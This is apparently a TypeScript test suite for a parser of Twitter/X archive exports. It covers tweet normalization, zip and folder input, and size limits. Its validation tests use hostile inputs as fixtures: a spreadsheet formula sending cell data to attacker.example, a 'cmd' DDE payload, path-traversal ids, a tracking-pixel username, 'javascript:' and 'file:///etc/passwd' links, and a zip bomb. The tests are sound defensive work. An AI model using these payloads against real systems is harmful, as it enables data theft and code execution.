import { strToU8, unzipSync, zipSync } from "fflate";
import { describe, expect, it } from "vitest";
import { CoreError } from "@erase/core";
import { normalizeTweet, parseArchive, parseYtd, readFileList } from "../../src/archive.ts";
import { basicArchiveFiles } from "../testing.ts";

describe("parseYtd", () => {
  it("parses everything after the first '='", () => {
    expect(parseYtd('window.YTD.like.part0 = [ { "like" : { "tweetId" : "1" } } ]')).toEqual([{ like: { tweetId: "1" } }]);
  });
  it("accepts a BOM and a trailing semicolon", () => {
    expect(parseYtd('﻿window.YTD.x.part0 = [1, "a=b"];\n')).toEqual([1, "a=b"]);
  });
  it("rejects files that aren't YTD arrays", () => {
    expect(() => parseYtd("nothing here")).toThrow();
    expect(() => parseYtd("window.YTD.x.part0 = {}")).toThrow();
  });
});

describe("parseArchive (hand-written archive)", () => {
  const archive = parseArchive(basicArchiveFiles());

  it("loads every tweets part and sorts by created_at, then numeric id", () => {
    expect(archive.raw.tweetFiles).toEqual(["data/tweets.js", "data/tweets-part1.js"]);
    expect(archive.posts.map((p) => p.id)).toEqual([
      "999",
      "1000",
      "1600000000000000001",
      "1600000000000000008",
      "1600000000000000002",
      "1600000000000000003",
      "1600000000000000004",
      "1600000000000000005",
      "1600000000000000006",
      "1600000000000000007",
    ]);
  });

  it("keeps raw wrappers in original file order", () => {
    expect(archive.raw.rawTweets.map((t) => `${t.file}#${t.index}:${t.id}`)).toEqual([
      "data/tweets.js#0:1600000000000000001",
      "data/tweets.js#1:1600000000000000002",
      "data/tweets.js#2:1600000000000000003",
      "data/tweets.js#3:1600000000000000004",
      "data/tweets.js#4:1600000000000000005",
      "data/tweets.js#5:1600000000000000006",
      "data/tweets.js#6:1600000000000000007",
      "data/tweets.js#7:1600000000000000008",
      "data/tweets-part1.js#0:1000",
      "data/tweets-part1.js#1:999",
    ]);
    const first = archive.raw.rawTweets[0]!.wrapper as { tweet: Record<string, unknown> };
    expect(Object.keys(first.tweet)[0]).toBe("edit_info");
    expect(first.tweet.source).toContain("Twitter Web App");
  });

  const byId = (id: string) => archive.posts.find((p) => p.id === id)!;

  it("normalizes a post with an entity, hashtag and URL", () => {
    expect(byId("1600000000000000001")).toEqual({
      id: "1600000000000000001",
      created_at: "2023-01-02T10:00:00Z",
      kind: "post",
      text: "Shipping my first Rust crate today &amp; loving it #rustlang https://t.co/AbC123",
      clean_text: "Shipping my first Rust crate today & loving it #rustlang",
      x_lang: "en",
      lang_class: "latin",
      reply_to_id: null,
      reply_to_handle: null,
      repost_of_handle: null,
      likes: 12,
      reposts: 3,
      urls: ["https://github.com/example/crate"],
      mentions: [],
      hashtags: ["rustlang"],
      has_media: false,
    });
  });

  it("normalizes a repost", () => {
    expect(byId("1600000000000000006")).toMatchObject({
      kind: "repost",
      clean_text: "Rust 2.0 is here > read the announcement",
      repost_of_handle: "rustlang",
      mentions: ["rustlang"],
      reply_to_id: null,
    });
  });

  it("normalizes replies (to others and to self)", () => {
    expect(byId("1600000000000000007")).toMatchObject({
      kind: "reply",
      clean_text: "thanks for the help!",
      reply_to_id: "1500000000000000000",
      reply_to_handle: "friend_1",
      mentions: ["friend_1", "other"],
      urls: ["https://example.com/help"],
      likes: 2,
    });
    expect(byId("1600000000000000008")).toMatchObject({
      kind: "reply",
      clean_text: "part two: tests pass now",
      reply_to_id: "1600000000000000001",
      reply_to_handle: "me_user",
    });
  });

  it("classifies Arabic, Arabizi, mixed and media-only posts", () => {
    expect(byId("1600000000000000002")).toMatchObject({ lang_class: "arabic", x_lang: "ar", likes: 5 });
    expect(byId("1600000000000000002").clean_text).toBe("الحمدُ للهِ على كل حال، يوم جميل في العمل");
    expect(byId("1600000000000000003")).toMatchObject({ lang_class: "arabizi", x_lang: "und" });
    expect(byId("1600000000000000004")).toMatchObject({ lang_class: "arabic" });
    expect(byId("1000")).toMatchObject({ lang_class: "latin", clean_text: "Happy new year يا جماعة 😂" });
    expect(byId("1600000000000000005")).toMatchObject({
      clean_text: "",
      lang_class: "none",
      x_lang: "zxx",
      has_media: true,
      urls: [],
      likes: 7,
      reposts: 1,
    });
  });

  it("unescapes entities in a single pass", () => {
    expect(byId("999").clean_text).toBe("<3 code > sleep &amp; coffee");
  });

  it("loads likes, the account without email, and deleted tweets", () => {
    expect(archive.likes).toEqual([
      {
        tweet_id: "1700000000000000001",
        full_text: "Great thread on embeddings and clustering https://t.co/a",
        expanded_url: "https://twitter.com/i/web/status/1700000000000000001",
      },
      {
        tweet_id: "1700000000000000002",
        full_text: null,
        expanded_url: "https://twitter.com/i/web/status/1700000000000000002",
      },
      {
        tweet_id: "1700000000000000003",
        full_text: "صباح الخير يا جماعة",
        expanded_url: "https://twitter.com/i/web/status/1700000000000000003",
      },
    ]);
    expect(archive.raw.account).toEqual({
      account_id: "42",
      username: "me_user",
      display_name: "Me",
      created_at: "2012-05-01T10:00:00.000Z",
      created_via: "web",
    });
    expect(JSON.stringify(archive.account)).not.toContain("someone@example.com");
    expect(archive.deleted).toHaveLength(1);
    expect(archive.deleted[0]).toMatchObject({
      id: "1550000000000000000",
      kind: "repost",
      repost_of_handle: "someone",
      deleted_at: "Fri Mar 03 12:00:00 +0000 2023",
    });
    expect(archive.posts.some((p) => p.id === "1550000000000000000")).toBe(false);
  });
});

describe("parseArchive inputs", () => {
  it("reads a zip with a top-level folder and ignores media", () => {
    const files: Record<string, Uint8Array> = {};
    for (const [path, content] of basicArchiveFiles("twitter-2026-12-11-abc/")) files[path] = strToU8(content);
    files["twitter-2026-12-11-abc/data/tweets_media/1600000000000000005-Abc.jpg"] = new Uint8Array([0xff, 0xd8, 0xff]);
    files["twitter-2026-12-11-abc/Your archive.html"] = strToU8("<html></html>");
    const zip = zipSync(files);
    const fromZip = parseArchive(zip);
    const fromMap = parseArchive(basicArchiveFiles());
    expect(fromZip.posts).toEqual(fromMap.posts);
    expect(fromZip.raw.tweetFiles).toEqual(["data/tweets.js", "data/tweets-part1.js"]);
    expect(parseArchive(zip.buffer.slice(zip.byteOffset, zip.byteOffset + zip.byteLength) as ArrayBuffer).posts).toHaveLength(10);
  });

  it("reads a folder upload map with byte contents and Windows separators", () => {
    const files = new Map<string, Uint8Array>();
    for (const [path, content] of basicArchiveFiles("my archive\\")) {
      files.set(path.replace(/\//g, "\\"), new TextEncoder().encode(content));
    }
    expect(parseArchive(files).posts).toHaveLength(10);
  });

  it("reads File-like objects from a folder upload", async () => {
    const list = [...basicArchiveFiles("archive/")].map(([path, content]) => ({
      name: path.split("/").pop()!,
      webkitRelativePath: path,
      text: async () => content,
    }));
    list.push({ name: "x.jpg", webkitRelativePath: "archive/data/tweets_media/x.jpg", text: async () => "binary" });
    const map = await readFileList(list);
    expect([...map.keys()].sort()).toEqual([
      "archive/data/account.js",
      "archive/data/deleted-tweets.js",
      "archive/data/like.js",
      "archive/data/tweets-part1.js",
      "archive/data/tweets.js",
    ]);
    expect(parseArchive(map).posts).toHaveLength(10);
  });

  it("orders multi-part files numerically", () => {
    const part = (n: number, id: string) =>
      `window.YTD.tweets.part${n} = [ { "tweet" : { "id_str" : "${id}", "full_text" : "post ${id}", "created_at" : "Mon Jan 02 10:00:00 +0000 2023", "favorite_count" : "0", "retweet_count" : "0", "lang" : "en" } } ]`;
    const archive = parseArchive({
      "data/tweets-part10.js": part(10, "3"),
      "data/tweets-part2.js": part(2, "2"),
      "data/tweets.js": part(0, "1"),
    });
    expect(archive.raw.tweetFiles).toEqual(["data/tweets.js", "data/tweets-part2.js", "data/tweets-part10.js"]);
    expect(archive.raw.rawTweets.map((t) => t.id)).toEqual(["1", "2", "3"]);
  });

  it("accepts the older tweet.js / tweet-partN.js names", () => {
    const one = (n: number, id: string) =>
      `window.YTD.tweet.part${n} = [ { "tweet" : { "id_str" : "${id}", "full_text" : "old post ${id}", "created_at" : "Mon Jan 02 10:00:00 +0000 2017", "favorite_count" : "0", "retweet_count" : "0", "lang" : "en" } } ]`;
    const archive = parseArchive({ "data/tweet.js": one(0, "1"), "data/tweet-part1.js": one(1, "2") });
    expect(archive.raw.tweetFiles).toEqual(["data/tweet.js", "data/tweet-part1.js"]);
    expect(archive.posts.map((p) => p.id)).toEqual(["1", "2"]);
  });

  it("fails clearly without tweets.js", () => {
    expect(() => parseArchive({ "data/like.js": "window.YTD.like.part0 = []" })).toThrow(/tweets\.js/);
  });
});

describe("normalizeTweet", () => {
  it("converts string counts and tolerates missing fields", () => {
    const p = normalizeTweet({
      id_str: "5",
      full_text: "hello there friend",
      created_at: "Sun Jan 01 01:30:00 +0300 2023",
      favorite_count: "1234",
      retweet_count: "0",
    });
    expect(p).toMatchObject({ id: "5", likes: 1234, reposts: 0, x_lang: "und", created_at: "2022-12-31T22:30:00Z" });
  });

  it("falls back to the text for the repost author", () => {
    const tweet = { id_str: "6", full_text: "RT @abc_1: hi there all", created_at: "Mon Jan 02 10:00:00 +0000 2023" };
    expect(normalizeTweet({ ...tweet, entities: {} }).repost_of_handle).toBe("abc_1");
  });
});

/** The CoreError code `fn` throws, or "no error". */
function codeOf(fn: () => unknown): string {
  try {
    fn();
  } catch (err) {
    if (err instanceof CoreError) return err.code;
    throw err;
  }
  return "no error";
}

const DATE = "Wed Jan 01 00:00:00 +0000 2020";
const tweet = (over: Record<string, unknown>) => ({ tweet: { id_str: "11", full_text: "مرحبا", created_at: DATE, ...over } });
const ytd = (name: string, items: unknown) => `window.YTD.${name}.part0 = ${JSON.stringify(items)}`;
const account = (over: Record<string, unknown> = {}) => [{ account: { accountId: "4242", username: "erase_test", ...over } }];

function archiveFiles(tweets: unknown, acc: unknown = account(), extra: Record<string, string> = {}): Record<string, string> {
  return { "data/tweets.js": ytd("tweets", tweets), "data/account.js": ytd("account", acc), ...extra };
}

describe("parseArchive validation (spec §1, input safety)", () => {
  it("accepts valid Arabic, Arabizi and mixed posts", () => {
    const a = parseArchive(
      archiveFiles([
        tweet({ id_str: "11", full_text: "الحمد لله على كل حال" }),
        tweet({ id_str: "12", full_text: "ana msh 3aref leh keda" }),
        tweet({ id_str: "13", full_text: "عندي meeting بكرة", in_reply_to_status_id_str: "11" }),
      ]),
    );
    expect(a.posts.map((p) => [p.id, p.reply_to_id])).toEqual([["11", null], ["12", null], ["13", "11"]]);
  });

  it.each([
    ["an id with an underscore", { id_str: "1_0", full_text: '=HYPERLINK("https://attacker.example/?d="&A1,"click")' }],
    ["an id with spaces", { id_str: " 11\n", full_text: "@SUM(1+1)*cmd|' /C calc'!A0" }],
    ["a path as id", { id_str: "../../tweets/999", full_text: "مرحبا" }],
    ["a 21-digit id", { id_str: "123456789012345678901", full_text: "ana mesh fahem" }],
    ["a numeric id", { id_str: 11, full_text: "rakam" }],
    ["a missing id", { id_str: undefined }],
    ["a malformed reply id", { in_reply_to_status_id_str: "../11", full_text: "رد" }],
    ["a malformed date", { created_at: "yesterday", full_text: "mixed عربي text" }],
    ["a count that is not a number", { favorite_count: "many" }],
  ])("refuses %s", (_, over) => {
    expect(codeOf(() => parseArchive(archiveFiles([tweet(over)])))).toBe("archive_invalid");
  });

  it("refuses wrappers and files of the wrong shape", () => {
    expect(codeOf(() => parseArchive(archiveFiles([{ not_a_tweet: {} }])))).toBe("archive_invalid");
    expect(codeOf(() => parseArchive(archiveFiles({ tweet: {} })))).toBe("archive_invalid");
    expect(codeOf(() => parseArchive({ "data/tweets.js": "window.YTD.tweets.part0 = [1," }))).toBe("archive_invalid");
  });

  it.each([
    ["a path as account id", { accountId: "../../../../escaped/pwn" }],
    ["an empty account id", { accountId: "" }],
    ["Markdown as username", { username: "![x](https://attacker.example/px.gif)" }],
    ["a bidi override in the username", { username: "erase\u202etset" }],
    ["a too long username", { username: "a_handle_that_is_too_long" }],
    ["an Arabic username", { username: "عربي" }],
  ])("refuses an account with %s", (_, over) => {
    expect(codeOf(() => parseArchive(archiveFiles([tweet({})], account(over))))).toBe("archive_invalid");
  });

  it("refuses a malformed deleted tweet", () => {
    const deleted = ytd("deleted_tweets", [tweet({ id_str: "x1", full_text: "حذفته" })]);
    expect(codeOf(() => parseArchive(archiveFiles([tweet({})], account(), { "data/deleted-tweets.js": deleted })))).toBe(
      "archive_invalid",
    );
  });

  it("keeps only http and https links", () => {
    const urls = [
      { url: "https://t.co/a", expanded_url: "javascript:alert(document.cookie)" },
      { url: "https://t.co/b", expanded_url: "HTTPS://example.com/عربي" },
      { url: "https://t.co/c", expanded_url: "file:///etc/passwd" },
      { url: "https://t.co/d", expanded_url: "http://example.com/keda" },
    ];
    const likes = ytd("like", [
      { like: { tweetId: "21", fullText: "صباح الخير", expandedUrl: "javascript:alert(1)" } },
      { like: { tweetId: "22", fullText: "sabah el 5eir", expandedUrl: "https://x.com/i/web/status/22" } },
    ]);
    const a = parseArchive(archiveFiles([tweet({ entities: { urls } })], account(), { "data/like.js": likes }));
    expect(a.posts[0]!.urls).toEqual(["HTTPS://example.com/عربي", "http://example.com/keda"]);
    expect(a.likes.map((l) => l.expanded_url)).toEqual([null, "https://x.com/i/web/status/22"]);
  });
});

describe("parseArchive limits", () => {
  const bomb = (size: number) =>
    zipSync(
      { "x/data/tweets.js": strToU8("window.YTD.tweets.part0 = [" + " ".repeat(size) + "]") },
      { level: 9 },
    );

  it("refuses a zip bomb from its declared sizes, before inflating it", () => {
    const zip = bomb(32 * 1024 * 1024);
    expect(zip.byteLength).toBeLessThan(1024 * 1024);
    const before = process.memoryUsage().arrayBuffers;
    expect(codeOf(() => parseArchive(zip, { maxUnpackedBytes: 1_000_000 }))).toBe("archive_too_large");
    expect(process.memoryUsage().arrayBuffers - before).toBeLessThan(8 * 1024 * 1024);
  });

  it("counts every data file against the cap and ignores files it never reads", () => {
    const files: Record<string, Uint8Array> = {};
    for (const [path, content] of basicArchiveFiles()) files[path] = strToU8(content);
    files["data/direct-messages.js"] = strToU8(" ".repeat(2_000_000));
    expect(parseArchive(zipSync(files), { maxUnpackedBytes: 1_000_000 }).posts).toHaveLength(10);
    files["data/tweets-part2.js"] = strToU8("window.YTD.tweets.part2 = [" + " ".repeat(2_000_000) + "]");
    expect(codeOf(() => parseArchive(zipSync(files), { maxUnpackedBytes: 1_000_000 }))).toBe("archive_too_large");
  });

  it("refuses a zip with too many members", () => {
    const files: Record<string, Uint8Array> = {};
    for (const [path, content] of basicArchiveFiles()) files[path] = strToU8(content);
    for (let i = 0; i < 20; i++) files[`data/tweets_media/${i}.jpg`] = new Uint8Array([i]);
    expect(codeOf(() => parseArchive(zipSync(files), { maxMembers: 10 }))).toBe("archive_too_large");
  });

  it("turns a broken zip into archive_invalid", () => {
    expect(codeOf(() => parseArchive(new Uint8Array([0x50, 0x4b, 0x05, 0x06, 1, 2, 3])))).toBe("archive_invalid");
  });

  it("caps folder uploads too", async () => {
    const big = archiveFiles([tweet({ full_text: "كلام ".repeat(100_000) })]);
    expect(codeOf(() => parseArchive(big, { maxUnpackedBytes: 100_000 }))).toBe("archive_too_large");
    const list = [{ name: "tweets.js", size: 5_000_000, webkitRelativePath: "a/data/tweets.js", text: async () => "never read" }];
    await expect(readFileList(list, { maxUnpackedBytes: 1_000_000 })).rejects.toMatchObject({ code: "archive_too_large" });
  });
});

describe("parseArchive reads only the entries it needs", () => {
  /** Zips with a large, compressible media entry, then wrecks that entry's compressed bytes: inflating it would throw. */
  const withPoisonedMedia = (extra: Record<string, Uint8Array> = {}): Uint8Array => {
    const media = new Uint8Array(200_000).fill(0x41);
    const files: Record<string, Uint8Array> = { ...extra, "root/data/tweets_media/1600000000000000005-Abc.mp4": media };
    for (const [path, content] of basicArchiveFiles("root/")) files[path] = strToU8(content);
    const zip = zipSync(files, { level: 9 });
    const name = strToU8("root/data/tweets_media/1600000000000000005-Abc.mp4");
    let at = -1;
    for (let i = 0; i + name.length < zip.length && at < 0; i++) {
      if (zip[i] === 0x50 && zip[i + 1] === 0x4b && zip[i + 2] === 3 && zip[i + 3] === 4 && name.every((b, j) => zip[i + 30 + j] === b)) at = i;
    }
    expect(at).toBeGreaterThanOrEqual(0);
    const extraLen = zip[at + 28]! + (zip[at + 29]! << 8);
    const start = at + 30 + name.length + extraLen;
    for (let i = start; i < start + 16; i++) zip[i] = 0xff; // a stored/inflated stream starting with these bytes is invalid
    return zip;
  };

  it("never inflates media: a damaged media entry does not matter", () => {
    const zip = withPoisonedMedia();
    expect(() => unzipSync(zip)).toThrow(); // proves the entry is unreadable if it were inflated
    expect(parseArchive(zip).posts).toHaveLength(10);
  });

  it("reads Arabic, Arabizi and mixed text out of a zip the same as from a map", () => {
    const text = `window.YTD.tweets.part0 = [{"tweet":{"id_str":"7","created_at":"Mon Jan 15 10:00:00 +0000 2024","full_text":"يا سلام ana ba7ebak el project ده 🚀 مع mixed text;","favorite_count":"0","retweet_count":"0","entities":{}}}];  \n`;
    const files = { "data/tweets.js": text };
    const zip = zipSync({ "data/tweets.js": strToU8(text) });
    expect(parseArchive(zip).posts).toEqual(parseArchive(files).posts);
    expect(parseArchive(zip).posts[0]!.text).toContain("يا سلام ana ba7ebak");
  });

  it("counts compressed sizes against the cap too", () => {
    const noise = new Uint8Array(400_000);
    for (let i = 0; i < noise.length; i++) noise[i] = (i * 2654435761) >>> 24; // does not compress
    const zip = zipSync({ "x/data/tweets.js": noise }, { level: 0 });
    expect(codeOf(() => parseArchive(zip, { maxUnpackedBytes: 300_000 }))).toBe("archive_too_large");
  });

  it("accepts the trailing forms of a YTD file", () => {
    expect(parseYtd("window.YTD.x.part0 = [1];")).toEqual([1]);
    expect(parseYtd("window.YTD.x.part0 = [1] ;  \n\n")).toEqual([1]);
    expect(parseYtd("window.YTD.x.part0 = [1]\n")).toEqual([1]);
  });
});
